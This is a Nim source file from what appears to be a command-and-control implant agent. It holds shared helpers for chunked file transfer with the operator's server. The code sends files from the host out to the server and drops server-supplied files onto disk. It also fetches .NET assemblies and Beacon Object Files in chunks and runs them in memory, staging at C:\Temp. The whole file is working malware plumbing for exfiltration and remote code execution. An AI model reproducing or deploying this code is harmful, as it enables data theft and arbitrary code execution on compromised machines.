## Chunked transfer helpers — shared by commands.execute() and
## persistence.resumeJob() so the logic lives in exactly one place.
import asyncdispatch
import base64
import json
import options
from os import fileExists
import config, task, http, debug
import ../commands/download
import ../commands/upload
# Aliased: the module exports a proc with the same name, which makes the
# bare module identifier ambiguous in Nim 2
import ../commands/execute_assembly as execasm
import ../commands/execute_bof as execbof

const EnvelopePrefixLen = 36  # UUID prefix length on server responses

proc stripEnvelope*(raw: string): JsonNode =
  ## Strip the 36-char UUID prefix and parse the remaining JSON body.
  when defined(AESPSK):
    parseJson(raw[EnvelopePrefixLen .. ^1])
  else:
    parseJson(decode(raw)[EnvelopePrefixLen .. ^1])

proc requestUploadChunk(jtemp: Job, cfg: Config, fileId: string, fullPath: string): Future[JsonNode] {.async.} =
  ## Ask the server for the next upload/assembly chunk and return the
  ## parsed "responses[0]" node.
  let uploadJson = %*
    {
      "action": "post_response",
      "responses": [{
        "upload": {
          "chunk_size": cfg.ChunkSize,
          "file_id": fileId,
          "chunk_num": jtemp.ChunkNum,
          "full_path": fullPath
        },
        "task_id": jtemp.TaskId
      }]
    }
  let data = when defined(AESPSK): $(uploadJson) else: encode(cfg.PayloadUUID & $(uploadJson), false)
  let resp = await Fetch(cfg, data, true)
  if resp.isNone:
    raise newException(IOError, "All servers exhausted while requesting upload chunk")
  result = stripEnvelope(resp.unsafeGet())["responses"][0]

proc handleDownload*(jtemp: Job, p: JsonNode, cfg: Config): Future[string] {.async.} =
  jtemp.Download = true
  let path = p["file_path"].getStr()
  debug "path for download: ", path
  if not fileExists(path):
    jtemp.TotalChunks = 0
    jtemp.Success = false
    jtemp.Completed = true
    return "Error file does not exist"

  jtemp.Path = await GetPath(path)
  jtemp.TotalChunks = await GetTotalChunks(path, cfg.ChunkSize)
  jtemp.FileSize = await GetFileSize(path)
  if jtemp.ChunkNum != jtemp.TotalChunks:
    result = await download.execute(jtemp.Path, cfg.ChunkSize, jtemp.ChunkNum, jtemp.TotalChunks, jtemp.FileSize)

proc handleUpload*(jtemp: Job, p: JsonNode, cfg: Config): Future[string] {.async.} =
  jtemp.Upload = true
  let filePath = p["remote_path"].getStr() & p["file_name"].getStr()
  let fileId = p["file"].getStr()
  jtemp.Path = filePath
  jtemp.FileId = fileId

  let r = await requestUploadChunk(jtemp, cfg, fileId, filePath)
  jtemp.TotalChunks = r["total_chunks"].getInt()
  jtemp.ChunkNum = r["chunk_num"].getInt()
  let chunkData = r["chunk_data"].getStr()

  result = await upload.execute(chunkData, filePath, jtemp.ChunkNum, cfg.ChunkSize, jtemp.TotalChunks)
  inc jtemp.ChunkNum
  if jtemp.ChunkNum >= jtemp.TotalChunks:
    jtemp.Completed = true
    jtemp.Success = true

proc handleAssembly*(jtemp: Job, p: JsonNode, cfg: Config): Future[string] {.async.} =
  jtemp.ExeAsm = true
  let fileId = p["file"].getStr()
  jtemp.FileId = fileId
  jtemp.Parameters = if p.hasKey("args"): p["args"].getStr() else: ""

  let r = await requestUploadChunk(jtemp, cfg, fileId, "C:\\Temp")
  jtemp.TotalChunks = r["total_chunks"].getInt()
  jtemp.ChunkNum = r["chunk_num"].getInt()
  let chunkData = r["chunk_data"].getStr()

  if jtemp.ChunkNum >= jtemp.TotalChunks:
    # File fits in a single chunk — assemble + execute immediately
    result = await execasm.execute(encode(chunkData), jtemp.Parameters, jtemp.TotalChunks)
    jtemp.Completed = true
    jtemp.Success = true
  else:
    jtemp.Chunks.add(chunkData)
    debug "Added Chunk ", jtemp.ChunkNum, " ", jtemp.TotalChunks
    inc jtemp.ChunkNum
    result = ""

proc handleBof*(jtemp: Job, p: JsonNode, cfg: Config): Future[string] {.async.} =
  ## BOF delivery mirrors handleAssembly (FR-13): the .o is delivered in
  ## server chunks; the single-chunk fast path runs immediately, larger
  ## files accumulate via Chunks and resume through resumeBof.
  ## The entry symbol rides in jtemp.Path so it survives chunk resume.
  jtemp.Bof = true
  let fileId = p["file"].getStr()
  jtemp.FileId = fileId
  jtemp.Parameters = if p.hasKey("args"): p["args"].getStr() else: ""
  jtemp.Path = if p.hasKey("entry") and p["entry"].getStr() != "":
                 p["entry"].getStr()
               else:
                 "go"

  let r = await requestUploadChunk(jtemp, cfg, fileId, "C:\\Temp")
  jtemp.TotalChunks = r["total_chunks"].getInt()
  jtemp.ChunkNum = r["chunk_num"].getInt()
  let chunkData = r["chunk_data"].getStr()

  if jtemp.ChunkNum >= jtemp.TotalChunks:
    # File fits in a single chunk, assemble + execute immediately
    result = await execbof.execute(encode(chunkData), jtemp.Parameters, jtemp.Path)
    jtemp.Completed = true
    jtemp.Success = true
  else:
    jtemp.Chunks.add(chunkData)
    debug "Added BOF chunk ", jtemp.ChunkNum, " ", jtemp.TotalChunks
    inc jtemp.ChunkNum
    result = ""

proc resumeDownload*(job: Job, cfg: Config): Future[string] {.async.} =
  if job.ChunkNum != job.TotalChunks:
    let s = await download.execute(job.Path, cfg.ChunkSize, job.ChunkNum, job.TotalChunks, job.FileSize)
    job.Response = s
    inc job.ChunkNum
    return s
  return ""

proc resumeUpload*(job: Job, cfg: Config): Future[string] {.async.} =
  let r = await requestUploadChunk(job, cfg, job.FileId, job.Path)
  job.TotalChunks = r["total_chunks"].getInt()
  let chunkData = r["chunk_data"].getStr()

  let s = await upload.execute(chunkData, job.Path, job.ChunkNum, cfg.ChunkSize, job.TotalChunks)
  job.Response = s
  inc job.ChunkNum
  if job.ChunkNum >= job.TotalChunks:
    job.Completed = true
    job.Success = true
  return s

proc resumeAssembly*(job: Job, cfg: Config): Future[string] {.async.} =
  let r = await requestUploadChunk(job, cfg, job.FileId, job.Path)
  job.TotalChunks = r["total_chunks"].getInt()
  job.ChunkNum = r["chunk_num"].getInt()
  job.Chunks.add(r["chunk_data"].getStr())

  if job.ChunkNum >= job.TotalChunks:
    # Final chunk received — assemble + execute
    var buf: string
    for c in job.Chunks:
      buf.add(decode(c))
    result = await execasm.execute(encode(encode(buf)), job.Parameters, job.TotalChunks)
    job.Response = result
    job.Completed = true
    job.Success = true
  else:
    inc job.ChunkNum
    result = ""

proc resumeBof*(job: Job, cfg: Config): Future[string] {.async.} =
  let r = await requestUploadChunk(job, cfg, job.FileId, "C:\\Temp")
  job.TotalChunks = r["total_chunks"].getInt()
  job.ChunkNum = r["chunk_num"].getInt()
  job.Chunks.add(r["chunk_data"].getStr())

  if job.ChunkNum >= job.TotalChunks:
    # Final chunk received — assemble + execute
    var buf: string
    for c in job.Chunks:
      buf.add(decode(c))
    result = await execbof.execute(encode(buf), job.Parameters, job.Path)
    job.Response = result
    job.Completed = true
    job.Success = true
  else:
    inc job.ChunkNum
    result = ""
